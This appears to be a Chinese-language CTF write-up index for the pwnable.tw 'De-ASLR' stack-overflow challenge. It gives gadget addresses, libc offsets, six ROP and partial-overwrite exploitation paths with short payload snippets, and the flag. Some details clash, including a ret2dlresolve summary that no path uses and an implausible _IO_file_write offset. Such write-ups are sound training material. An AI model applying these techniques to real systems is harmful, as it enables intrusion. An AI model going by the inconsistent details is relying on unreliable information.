---
tags:
  - ret2dlresolve
  - rop
  - information-leak
platform: pwnable.tw
points: 500
arch: x86-64
libc: glibc-2.23
relro: full
canary: no
nx: yes
pie: no
references:
  - https://pwnable.tw/challenge/
description: "一个仅有 gets() 而没有任何输出函数的栈缓冲区溢出，通过 ret2dlresolve 解析 system() 并执行 shell。"
proof-of-concept: no
---

# De-ASLR — pwnable.tw (500 pts)

[← 返回 pwnable.tw 挑战索引](README.md)

> `nc chall.pwnable.tw 10402`
>
> Flag: `FLAG{R0P_H4rd_TO_D3F3AT_ASLR}`

## 挑战概览

一个极小的 x86-64 二进制，唯一导入的函数是 `gets()` —— 没有输出函数、没有 `syscall` gadget、没有 `write`/`puts`/`printf`。Full RELRO 阻止了 GOT 覆盖。核心挑战：在二进制本身**没有任何泄露通道**的情况下击败 ASLR。

```bash
checksec:
  Arch:     amd64-64-little
  RELRO:    Full RELRO           # GOT is read-only
  Stack:    No canary found
  NX:       NX enabled
  PIE:      No PIE (0x400000)    # fixed code/data addresses
```

## 二进制分析

反编译后的程序非常简单：

```c
int main() {
    char buf[0x10];
    gets(buf);   // stack buffer overflow
    return 0;
    // compiled with: leave; ret
}
```

- 栈溢出在偏移 **0x18** 处（0x10 缓冲区 + 0x8 保存的 RBP）覆盖返回地址。
- `leave; ret` 位于 `main` 末尾，通过控制 RBP 实现**栈迁移**。
- `gets()` 可以通过 `gets@plt`（0x400430）反复调用，把数据布置到可写内存中。
- `.data`/`.bss` 段（位于 `0x601000–0x602000`）可写且地址固定。

## 漏洞

### V1 — 通过 `gets()` 的栈缓冲区溢出

```c
char buf[0x10];
gets(buf);  // no bounds checking, reads until newline
```

**影响：** 从偏移 0x18 起构造任意 ROP 链。限制：payload 中不允许出现换行（`\n` / `0x0a`）字节。

### V2 — 没有输出函数（真正的挑战）

二进制只导入了 `gets`。程序中不存在 `write`、`puts`、`printf` 或 `syscall` 指令。Full RELRO 意味着 GOT 不能被覆盖。这意味着**无法用传统泄露方式击败 ASLR** —— 利用必须采用以下方式之一：
- 完全靠寄存器/内存操作计算出 libc 地址（无泄露），或
- 从 libc 内部构造出一条输出通道，或
- 暴力破解部分覆盖。

## 可用 Gadget

来自 `__libc_csu_init` 及其他代码（无 PIE，因此所有地址固定）：

```asm
0x4005c3: pop rdi ; ret
0x4005c1: pop rsi ; pop r15 ; ret
0x4005bd: pop rsp ; pop r13 ; pop r14 ; pop r15 ; ret    # stack pivot
0x4005ba: pop rbx ; pop rbp ; pop r12 ; pop r13 ; pop r14 ; pop r15 ; ret
0x4005a0: mov rdx, r13 ; mov rsi, r14 ; mov edi, r15d ; call [r12+rbx*8]  # ret2csu CALL
0x4005a9: call [r12+rbx*8]                                # ret2csu CALL (alt entry)
0x400562: push r14 ; ... (csu_init prologue, stores r14 to stack/memory)
0x4004f8: adc dword [rbp+0x48], edx ; mov ebp, esp ; call deregister  # arithmetic write
0x4004a0: pop rbp ; ret
0x400554: leave ; ret                                      # stack pivot via RBP
0x400440: _start                                           # re-enters main, grows stack
0x400536: main
0x4003f9: ret                                              # ret sled
0x400495: jmp rax
0x4005ce: add byte ptr [rax], al ; ret                     # byte-level memory write
```

`call [r12+rbx*8]` gadget 是关键 —— 它能够通过**从基指针可达的任意内存位置**进行间接调用，包括 GOT 条目和 libc 内部函数表。

## 利用路径

所有解法都从同一个栈溢出开始，但在如何击败 ASLR 上大相径庭。

---

### 路径 A — 无泄露：GOT 迁移 + `adc` 算术 → `execve`（确定性）

**使用者：** exp.py、解法 186、2233

**思路：** 完全不泄露任何东西。而是把已解析的 `gets@libc` 地址从只读 GOT 中 **pop** 到寄存器，**存**到可写内存，再**加上**一个常量偏移把它变成 `execve@libc` —— 全部使用固定地址的 gadget。

**步骤：**

1. **第一阶段溢出：** ROP 调用 `gets@plt` 把二阶段链读入 `.data`（0x601000），然后把 `rsp` 迁移到 GOT 区域（0x600FE8），使用 `pop rsp`。

2. **GOT pop：** 在 GOT 迁移处，`pop r14` 把 `gets@got`（0x600FF0）—— 即**已解析的 `gets` 的 libc 地址** —— 载入 `r14`。随后链返回到 `.data`。

3. **保存 r14：** 执行 `push r14`（经由 0x400562 处的 `__libc_csu_init` 序言），把 `gets@libc` 写入一个已知的 `.data` 槽位（例如 0x6010F0）。

4. **算术变换：** 使用 `ret2csu` 设置 `edx = execve_offset - gets_offset`（= 0x5CE40），然后 `adc [rbp+0x48], edx` gadget 把这个常量加到已保存的 `gets@libc` 上，使其变成 `execve@libc`。

5. **调用 execve：** 再一次 `ret2csu` 设置 `rdi = &"/bin/sh"`（位于 `.data`）、`rsi = 0`、`rdx = 0`、`r12 = &slot`（存放 `execve` 地址的位置），然后 `call [r12]` → `execve("/bin/sh", 0, 0)`。

```python
# Core offsets (libc 2.23)
GETS_OFF    = 0x6ED80
EXECVE_OFF  = 0xCBBC0
DELTA       = EXECVE_OFF - GETS_OFF  # = 0x5CE40
```

**可靠性：** 约 100% 确定性。仅在极罕见的情况下失败：`gets@libc` 低 32 位加 0x5CE40 时跨过 4GB 边界产生进位。

---

### 路径 B — 通过 `_IO_file_write` 泄露 + ret2csu（确定性）

**使用者：** 解法 278、1384、18324、24887、27878、1461

**思路：** `call [r12+rbx*8]` gadget 可以调用**存储在 libc 数据段中的任意函数指针** —— 包括 `_IO_file_write`，它来自 `_IO_file_jumps` / `_IO_proc_jumps` vtable。这实际上制造出了一个 `write()` 输出通道。

**步骤：**

1. 把栈迁移到 `.bss`：通过 `leave; ret`，配合受控的 RBP。

2. **获取 libc 数据指针：** 再次调用 `_start` 或 `main` —— 这会让 `__libc_start_main` 把 libc 地址压入新栈。或者，`gets()` 会把 `stdin` 的地址（一个 libc 指针）存到栈上。

3. **弹出 libc 指针**到 `r12`，使用 `pop r12; pop r13; pop r14; pop r15; ret`（0x4005BC）。

4. **计算 `rbx` 偏移**，使 `[r12 + rbx*8]` 指向 libc 数据中的 `_IO_file_write` 函数指针。设置一个伪造的 `FILE` 结构，令 `_fileno = 1`（stdout）、`rsi = GOT address`、`rdx = 8`（长度）。

5. **调用 `_IO_file_write`**（通过 ret2csu）→ 把一个 GOT 条目（例如 `__libc_start_main@got`）的 8 字节泄露到 stdout → **libc 基址**。

6. 返回 `main`，读取最终 payload：`pop rdi; &"/bin/sh"; system` 或 `one_gadget`。

**可靠性：** 一旦理解栈布局即为确定性。从 libc 数据指针到 vtable 条目的 `rbx` 偏移是固定的 libc 常量。

---

### 路径 C — 部分覆盖 + 暴力破解（1/16 到 1/4096）

**使用者：** 解法 1303、2567、1980、2121、15989

**思路：** 调用 `gets()` 或 `_start` 之后，libc 地址会残留在栈上或 `.bss` 中。部分覆盖这种地址的低字节，使其指向一个 `one_gadget` 或 `system`。由于 ASLR 会随机化高位，这需要暴力破解 4–12 位。

**变体：**

- **1.5 字节覆盖（1/4096）：** 用 one_gadget 的低字节覆盖 libc 残留地址的 2 个字节。用 `ret` sled 填充，让链滑入其中。

  ```python
  # Solution 2567 — simplest possible exploit
  r.sendline('A'*24 + flat(ret)*18 + '\xc4\x16')  # overwrite with one_gadget low bytes
  ```

- **1 字节覆盖（1/16）：** 只覆盖 `gets()` 内部留下的一个 libc 返回地址的 1 个字节（例如 `_IO_getline_info+292` → 把低字节改掉，落到 `_IO_getline_info+208`）。然后用 `add byte ptr [rax], al` gadget 调整第二个字节。

  ```python
  # Solution 15989 — change _IO_getline_info address, use as computation gadget
  p.sendline(stage1)  # partial overwrite of libc address
  p.sendline('\x98')  # set low byte
  # ... use add [rax], al to fix second byte (1/16 brute force)
  ```

- **栈残留 + `_start` 循环：** 反复调用 `_start`，把 libc 地址压到栈上 `.bss` 内可预测的偏移处，然后覆盖它们的低字节。

**可靠性：** 每次尝试 1/16 到 1/4096。实现简单但需要重试循环。

---

### 路径 D — 返回到 `_dl_init` / 动态链接器（高级，确定性）

**使用者：** 解法 1626

**思路：** glibc 动态链接器（`ld.so`）会把调用构造函数的机制留在栈上。通过正确设置寄存器并返回到 `_dl_init` 的构造函数分派循环中，同时配合伪造的 `link_map` 结构（位于 `.data` 中），就能诱使链接器把 `gets@got + system_offset` 当作初始化函数来调用。

**步骤：**

1. 准备一个伪造的 `link_map` 结构，放在 `.data` 中，令 `l_info[DT_INIT]` 指向 `gets@got - 8`（以经由 GOT 间接寻址）。
2. 设置 `r14 = &fake_link_map`、`rbx = 1`、`rdi = &"/bin/sh"`。
3. 返回到 `_dl_init` 的构造函数循环 —— 它会调用 `[gets@got]`，而 system 偏移已通过结构布局预先应用。

**可靠性：** 确定性，但依赖确切的链接器版本/行为。跨 glibc 版本较脆弱。

---

### 路径 E — `_IO_getline_info` Gadget + `jmp rax`（接近确定性）

**使用者：** 解法 13204

**思路：** 调用 `gets()` 后，经由 `_IO_getline_info` 的返回路径会在栈上留下一个 libc 地址。`_IO_getline_info+208` 的代码执行 `mov rax, rbp; sub rax, [rsp+8]; ... ret`，在 `rax` 中计算出任意 libc 地址。结合 `jmp rax`，这就变成了 `call <anywhere in libc>`。

**步骤：**

1. 把栈迁移到 `.bss`，调用 `gets()` 把 `_IO_getline_info+292` 留在栈上。
2. 使用 `add byte ptr [rax], al`（0x4005CE）把低字节从 `+292` 改为 `+208`。
3. 把距离 `rbp - one_gadget` 放到 `[rsp+8]`，这样 `mov rax, rbp; sub rax, [rsp+8]` 就计算出 `one_gadget` 并存入 `rax`。
4. `jmp rax` → shell。

**可靠性：** 需要低字节修复成功（需要特定的堆/栈对齐）。正确调整 `.bss` 地址后接近确定性。

---

### 路径 F — 伪造 `FILE` 结构 → `_IO_flush` 泄露（确定性）

**使用者：** 解法 1461

**思路：** 伪造一个 `FILE`（`_IO_FILE`）结构并放在 `.bss` 中，令 `_fileno = 1`，缓冲区指针指向 GOT。然后调用 `gets()`，让 `rdi` 指向伪造 FILE 附近 —— 当 `gets()` 内部通过 `_IO_file_write` 刷新 stdout 时，会把 GOT 内容写到 fd 1。

**步骤：**

1. 迁移到 `.bss`，调用 `main` 留下 `_IO_2_1_stdin_` 地址。
2. 构造伪造的 FILE：`_flags = 0xFBAD0800`、`_IO_write_base = GOT`、`_IO_write_ptr = GOT+8`、`_fileno = 1`。
3. 调用 `gets()`，让 `rdi` 指向伪造 FILE 区域 —— 内部 stdio 机制会对我们的伪造结构调用 `_IO_file_write`，把 GOT 泄露到 stdout。
4. 收到泄露，计算 libc 基址，返回到 `one_gadget`。

**可靠性：** 确定性。需要理解 glibc stdio 内部机制。

## 利用原语总结

| 原语 | 来源 | 可靠性 |
|-----------|--------|-------------|
| 栈溢出 | 0x10 缓冲区上的 `gets()` | 确定性 |
| 栈迁移 | `leave; ret` 或 `pop rsp` | 确定性 |
| 任意 `.bss` 写 | 通过 ROP 调用 `gets@plt` | 确定性 |
| 从 GOT 载入寄存器 | `pop rsp` 迁移到 GOT，再 `pop r14` | 确定性 |
| 对已保存 libc 地址做算术 | `adc [rbp+0x48], edx` | 确定性 |
| 通过 libc vtable 间接调用 | `call [r12+rbx*8]` + 计算偏移 | 确定性 |
| 部分覆盖 libc 地址 | 覆盖栈残留地址的低字节 | 1/16 – 1/4096 |
| 字节级内存编辑 | `add byte [rax], al` | 确定性（若 rax 可控） |

## 偏移（pwnable.tw `libc_64.so.6`，glibc 2.23）

```python
gets            = 0x6ED80
execve          = 0xCBBC0
system          = 0x45390
__libc_start_main = 0x20740
_IO_2_1_stdin_  = 0x3C38E0
_IO_file_write  = 0x7A6B70
__free_hook     = 0x3C57A8
__malloc_hook   = 0x3C3B10
bin_sh          = 0x18C177
one_gadgets     = [0x45216, 0x4526a, 0xef6c4, 0xf0567]
```

## 二进制 Gadget（固定地址，无 PIE）

```python
POP_RDI     = 0x4005C3   # pop rdi ; ret
POP_RSI_R15 = 0x4005C1   # pop rsi ; pop r15 ; ret
POP_RSP     = 0x4005BD   # pop rsp ; pop r13 ; pop r14 ; pop r15 ; ret
POP6        = 0x4005BA   # pop rbx ; pop rbp ; pop r12 ; pop r13 ; pop r14 ; pop r15 ; ret
CSU_CALL    = 0x4005A0   # mov rdx,r13 ; mov rsi,r14 ; mov edi,r15d ; call [r12+rbx*8]
CSU_INIT    = 0x400562   # push r14 ; ... (csu prologue, stores regs to stack)
ADC_WRITE   = 0x4004F8   # adc dword [rbp+0x48], edx ; mov ebp,esp ; call deregister
ADD_BYTE    = 0x4005CE   # add byte ptr [rax], al ; ret
POP_RBP     = 0x4004A0   # pop rbp ; ret
LEAVE_RET   = 0x400554   # leave ; ret (stack pivot)
GETS_PLT    = 0x400430   # gets@plt
JMP_RAX     = 0x400495   # jmp rax
RET         = 0x4003F9   # ret (nop sled)
START       = 0x400440   # _start
MAIN        = 0x400536   # main
```

## 解法 write-up

| 文件 | 主路径 | 关键技术 | 备注 |
|------|-------------|---------------|-------|
| `186.md` | A | adc gadget + push r14，无泄露 execve | 干净且确定性的解法 |
| `278.md` | B | `_IO_new_file_write`，经由 `call [r12+rbx*8]` | Ruby；使用 stdin 指针 + vtable 偏移 |
| `1303.md` | C | 对 system 地址做 1.5 字节暴力破解 | GOT 迁移后的部分覆盖 |
| `1384.md` | B | `_IO_file_write` 泄露，经由 vtable | ret 到 `_start` 获取 libc 指针；gadget 搜索详细 |
| `1461.md` | F | 伪造 FILE 结构 flush 泄露 | 构造 `_IO_FILE`，位于 `.bss` 中 |
| `1562.md` | E | `_IO_getline_info` + 栈残留 | 新颖：利用 libc 内部栈残留 |
| `1626.md` | D | 返回到 `_dl_init` 构造函数循环 | 伪造 `link_map` 结构 |
| `1852.md` | B | ret 到 `_start`/`main` + `_IO_file_write` | `call [r12+rbx*8]`，配合负 `rbx` |
| `1912.md` | A 的变体 | `sub eax` + `add [rax]` 算术 | 手工构造 libc 地址 |
| `1980.md` | C | 部分覆盖 one_gadget 低字节 | 1/16 暴力破解，经由 `add byte [rax], al` |
| `2121.md` | C | `_start` 循环 + 部分覆盖 | 放置 libc 地址，覆盖为 `system` |
| `2233.md` | A | `adc` + `__malloc_initialize_hook` | 用 malloc hook 代替 execve |
| `2567.md` | C | 12 位暴力破解，3 行利用 | 最简单的解法：`ret*18 + '\xc4\x16'` |
| `10128.md` | B | 泄露 `gets@got`，经由 `_IO_file_write` | C++ 利用脚本 |
| `13204.md` | E | 把 `_IO_getline_info+208` 作为计算 gadget | 调整低字节后 `jmp rax` |
| `15989.md` | E | `_IO_getline_info` + `syscall; ret` | 把残留地址转为 syscall gadget |
| `18324.md` | B | `call [r12+rbx*8]`，带负 rbx | 通过 `_IO_file_write` 泄露 GOT |
| `24887.md` | B | ret2csu + 伪造 FILE | C++ 利用脚本；泄露链干净 |
| `26207.md` | B | ret2csu，`_IO_file_write` | 详细的栈管理 |
| `27878.md` | B | ret2csu，负 `rbx` | 通过 `_IO_proc_jumps` vtable 泄露 |

## 文件

| 文件 | 描述 |
|------|-------------|
| `exp.py` | 可用的利用脚本（路径 A：无泄露 `adc` 算术） |
| `desc.txt` | 题目描述 |
| `artifacts/deaslr` | 题目二进制（x86-64，无 PIE，Full RELRO） |
| `artifacts/libc_64.so.6` | 远程 libc（glibc 2.23） |
| `solution/*.md` | 社区 write-up（77 篇） |
